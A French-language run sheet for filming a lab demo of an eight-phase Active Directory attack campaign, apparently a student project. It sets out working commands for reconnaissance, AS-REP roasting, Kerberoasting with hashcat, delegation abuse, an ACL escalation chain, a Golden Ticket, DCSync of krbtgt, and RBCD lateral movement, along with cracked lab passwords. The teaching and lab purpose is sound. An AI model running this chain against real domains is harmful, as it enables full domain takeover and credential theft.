# Déroulé de la campagne — ce qui passe à l'écran, dans l'ordre

À lire **avant** d'enregistrer. Donne, phase par phase, les commandes
réellement exécutées, ce qu'il faut voir s'afficher, et ce que chacune prouve.

Durée mesurée sur le labo AWS le 2026-12-24, annuaire propre :
**2 min 35 s** pour les huit phases, 8/8 en `REUSSIE`.

Chaque commande tourne sur **KALI01**. Aucune ne s'exécute sur DC01.

---

## Comment répéter sans filmer

C'est l'étape qu'il ne faut pas sauter. Deux commandes.

```bash
cd /home/ubuntu/scripts/03-attaques
```

```bash
MODE_DEMO=1 PAUSE_DEMO=0 ./campagne-complete.sh
```

`MODE_DEMO=1` affiche la commande avant de la lancer, puis son interprétation.
`PAUSE_DEMO=0` supprime les attentes de touche : ça défile sans intervention.

Pour avancer **pas à pas**, en contrôlant chaque étape :

```bash
MODE_DEMO=1 ./campagne-complete.sh
```

Là, le script s'arrête après chaque étape et attend `Entrée`. C'est le bon mode
pour une première lecture : tu vois ce qui s'affiche, tu comprends pourquoi,
et tu décides quand passer à la suite.

Pour n'essayer qu'une phase :

```bash
MODE_DEMO=1 ./campagne-complete.sh 3
```

**Attention au butin.** Invoquée seule, une phase réclame ce que les
précédentes ont extrait. La phase 3 lancée sans la 2 annoncera
« chaîne rompue en amont » — ce n'est pas un bug, c'est le comportement voulu.
Pour essayer une phase tardive, enchaîner depuis le début :
`./campagne-complete.sh 1 2 3`.

---

## Phase 1 — Reconnaissance

**Ce que l'attaquant possède au départ : rien.** Un accès réseau, pas un
identifiant.

### A. Posture anonyme

| Étiquette | Commande | Ce qu'on doit voir |
|---|---|---|
| `A1` | `dig @10.10.10.10 _kerberos._tcp.dc._msdcs.pfa.local SRV` | l'enregistrement SRV qui désigne DC01 |
| `A2` | `dig @10.10.10.10 _ldap._tcp.dc._msdcs.pfa.local SRV` | idem pour LDAP |
| `A3` | `nmap -sV -Pn -p 53,88,135,139,389,445,464,636,3268,3269,3389,5985,9389` | 88 et 389 ouverts = contrôleur de domaine |
| `A4` | `ldapsearch -x -s base -b ''` (RootDSE) | `namingContexts: DC=pfa,DC=local` **sans authentification** |
| `A5` | `ldapsearch -x '(objectClass=user)'` anonyme | selon la configuration, la liste ou un refus |
| `A6` | `smbclient -L //10.10.10.10 -N` | session nulle |
| `A7` | `kerbrute userenum` | les comptes qui existent, devinés sans mot de passe |

**Ce que ça prouve** : le domaine se décrit lui-même à un inconnu. `A4` est la
capture à garder — elle montre le nom du domaine obtenu sans aucun identifiant.

### B. Posture authentifiée

À partir d'ici, le script utilise `j.martin` — un compte **volontairement
fourni**, qui représente « l'attaquant a mis la main sur un compte ordinaire ».
Ce n'est pas une triche : c'est l'hypothèse de départ, et il faut la dire au
jury.

| Étiquette | Cherche | Ce que ça révèle |
|---|---|---|
| `B1` | tous les utilisateurs | 31 comptes |
| `B2` | tous les groupes | l'imbrication des groupes |
| `B3` | tous les ordinateurs | DC01, WS01, WS02 |
| `B4` | `(servicePrincipalName=*)` | **les comptes kerberoastables** |
| `B5` | `userAccountControl:...:=4194304` | **les comptes sans pré-authentification** |
| `B6` | délégations | unconstrained, constrained, RBCD |
| `B7` | politique de mots de passe | seuil de verrouillage à **0** |
| `B9` | `ms-DS-MachineAccountQuota` | **10** — tout utilisateur peut créer des machines |

`B4`, `B5` et `B9` cartographient à elles seules toutes les attaques qui
suivent. C'est le moment le plus important de la reconnaissance.

---

## Phase 2 — AS-REP Roasting

**Le premier compte, sans aucun identifiant de départ.**

```
GetNPUsers.py pfa.local/ -usersfile <liste> -dc-ip 10.10.10.10 -no-pass -format hashcat
hashcat -m 18200 -a 0 <hashes> rockyou.txt --force
hashcat -m 18200 <hashes> --show
```

**Ce qu'on doit voir** : trois condensats `$krb5asrep$23$`, puis **deux mots de
passe cassés sur trois**.

Le `23` est le point à expliquer : c'est RC4-HMAC, dont la clé **est le
condensat NT du mot de passe**. C'est pour ça que hashcat peut attaquer.

Résultat attendu : `l.fontaine` / `Football1`. Le script l'écrit dans le butin,
et **toutes les phases suivantes partent de là**.

`o.chevalier` résiste — son mot de passe n'est pas dans rockyou. C'est un
témoin utile : la vulnérabilité est la configuration, la réussite dépend du
mot de passe.

---

## Phase 3 — Kerberoasting

```
GetUserSPNs.py pfa.local/l.fontaine:Football1 -dc-ip 10.10.10.10
GetUserSPNs.py ... -request -outputfile <hashes>
hashcat -m 13100 -a 0 <hashes> rockyou.txt --force
hashcat -m 13100 -a 6 <hashes> <mots> '?d?d?d?d?s' --force
```

**Ce qu'on doit voir** : 4 tickets, tous en `$krb5tgs$23$` (RC4). Le
dictionnaire en casse une partie ; **l'attaque hybride fait tomber le reste**.

C'est le plan le plus pédagogique de la vidéo : quatorze millions d'entrées
échouent, puis cinq mots construits sur le nom du domaine suivis de
`?d?d?d?d?s` réussissent. La faiblesse n'était pas la longueur, c'était la
prévisibilité.

Résultat attendu : `svc_web` / `Sunshine1`, écrit au butin.

---

## Phase 4 — Délégation contrainte (première voie)

```
getTGT.py pfa.local/svc_web:Sunshine1 -dc-ip 10.10.10.10
getST.py -spn <spn> -impersonate Administrator pfa.local/svc_web:Sunshine1
secretsdump.py -k -no-pass -just-dc-user krbtgt dc01.pfa.local
```

**Ce qu'on doit voir** : un ticket obtenu **au nom de l'Administrateur**, sans
jamais connaître son mot de passe, puis le condensat de `krbtgt`.

Le mécanisme à nommer : S4U2Self puis S4U2Proxy. Le compte a le droit de
demander un ticket « pour le compte de » n'importe qui.

À ce point, **le domaine est tombé**.

---

## Phase 5 — Chaîne d'ACL (seconde voie)

Quatre sauts, tous avec `bloodyAD`, en repartant de `l.fontaine` seule.

| Saut | Commande | Effet |
|---|---|---|
| 0 | `get writable --detail` | liste ce que `l.fontaine` peut modifier |
| 1 | `add groupMember GG_Helpdesk l.fontaine` | elle s'ajoute elle-même |
| 2 | `set password t.dubois <nouveau>` | elle réinitialise un mot de passe |
| 3 | `add genericAll GG_IT_Admins l.fontaine` | porte dérobée posée par `t.dubois` |
| 3bis | `add groupMember GG_IT_Admins l.fontaine` | elle entre dans le groupe |
| 4 | `secretsdump.py -just-dc-user krbtgt` | DCSync |

**Au saut 0, trier.** La sortie liste des dizaines d'attributs que
`l.fontaine` peut écrire **sur sa propre fiche** — téléphone, code postal,
photo. Ce ne sont pas des vulnérabilités : Active Directory accorde ces jeux de
propriétés à tout utilisateur depuis Windows 2000. Le script le dit à l'écran,
et c'est une distinction qu'un jury peut demander.

**Le saut 3 est redondant** et il faut l'assumer : `t.dubois` est déjà membre de
`GG_IT_Admins` par construction (`01-build-ad.ps1` l. 153), donc le `WriteDacl`
qu'on lui accorde sur ce même groupe n'ajoute aucun privilège. C'est une
imperfection du scénario, documentée dans `evidence/06-acl/notes.md`. Mieux vaut
le dire que de se le faire remarquer.

⚠ **Cette phase écrit dans l'annuaire.** Elle ne revient pas seule en arrière.

---

## Phase 6 — Golden Ticket

```
lookupsid.py pfa.local/l.fontaine:Football1@10.10.10.10 0
ticketer.py -nthash <krbtgt> -domain-sid <sid> -domain pfa.local <compte-fantome>
secretsdump.py -k -no-pass -just-dc-user Administrator dc01.pfa.local
getST.py -k -no-pass -spn cifs/dc01.pfa.local -impersonate Administrator
```

**Ce qu'on doit voir** : un ticket forgé pour un compte **qui n'existe pas dans
l'annuaire** — le script le prouve en cherchant le compte et en ne le trouvant
pas — puis une réplication réussie du mot de passe de l'Administrateur.

La dernière commande **échoue volontairement**, avec `KDC_ERR_TGT_REVOKED`.
C'est la validation PAC_REQUESTOR (KB5020805, novembre 2022) : depuis ce
correctif, un ticket forgé pour un compte inexistant passe DCSync mais pas
S4U2Self. Ne pas la cacher — montrer la limite est plus solide que prétendre
que tout marche.

---

## Phase 7 — Mouvement latéral RBCD

```
nxc ldap ... -M maq                                    # quota = 10
addcomputer.py -computer-name EVIL$ ...                # on crée une machine
bloodyAD ... add rbcd 'WS02$' 'EVIL$'                  # délégation
bloodyAD ... get object 'WS02$' --attr msDS-AllowedToActOnBehalfOfOtherIdentity
getST.py -spn cifs/ws02.pfa.local -impersonate Administrator pfa.local/EVIL$:...
secretsdump.py -k -no-pass ws02.pfa.local
```

**Ce qu'on doit voir** : `ms-DS-MachineAccountQuota = 10`, donc un utilisateur
ordinaire crée un compte machine, s'en sert comme identité de délégation, et
obtient l'Administrateur local de WS02.

Deux choix techniques à savoir défendre :
- `bloodyAD add rbcd` **et non** `rbcd.py` : ce dernier réclame MD4, retiré
  d'OpenSSL 3.
- `unset KRB5CCNAME` avant la demande de ticket : sans ça, le ticket forgé de
  la phase 6 serait réutilisé et `getST.py` échouerait sur `KDC_ERR_TGT_REVOKED`
  — avec un message qui ne désigne jamais la vraie cause. La précaution est
  prise dans **trois** phases, la 4, la 6 et la 7, chacune demandant un ticket
  neuf.

⚠ **Cette phase écrit dans l'annuaire** : elle y crée `EVIL$`.

---

## Phase 8 — Cartographie BloodHound

```
bloodhound-ce-python -u <user> -p <pass> -d pfa.local -ns 10.10.10.10 -c All --zip
unzip -l <archive>
```

Le collecteur n'est pas codé en dur : le script prend le premier disponible
parmi ceux qu'il connaît, ce qui évite de casser si seul `bloodhound-python`
est installé au lieu de la variante CE.

Produit l'archive à charger dans BloodHound. L'analyse graphique se fait
ensuite à la main — ce n'est pas scriptable, et c'est très bien ainsi : les
captures de graphes sont parmi les plus parlantes du rapport.

---

## Le récapitulatif

À la fin, le script imprime le tableau des huit phases et trois états
possibles. **Ils ne sont pas cosmétiques.**

| État | Sens |
|---|---|
| `REUSSIE` | l'attaque a abouti |
| `ROMPUE` | le prérequis manque — la phase précédente n'a rien extrait |
| `ECHEC(n)` | la phase a planté, code de sortie `n` |

`ROMPUE` est ce qui doit remplir le tableau comparatif du chapitre 7. La
distinction est le cœur de la démonstration : le correctif n'a pas rendu
l'attaque difficile, **il l'a rendue sans objet**.

---

## Avant d'appuyer sur enregistrer

| | |
|---|---|
| Annuaire propre | restaurer DC01 depuis `ami-0776ebb2558d996a3` — les phases 5 et 7 l'ont sali |
| Horloge | `sudo chronyc -a makestep` — au-delà de 5 min d'écart, Kerberos refuse tout |
| Répétition faite | ne **jamais** filmer une première exécution |
| Butin vide | l'orchestrateur l'archive tout seul au démarrage |
| Durée de session | ne pas lancer une prise à la troisième heure des quatre |

Enregistrement et montage : [../scripts/05-video/README.md](../scripts/05-video/README.md).
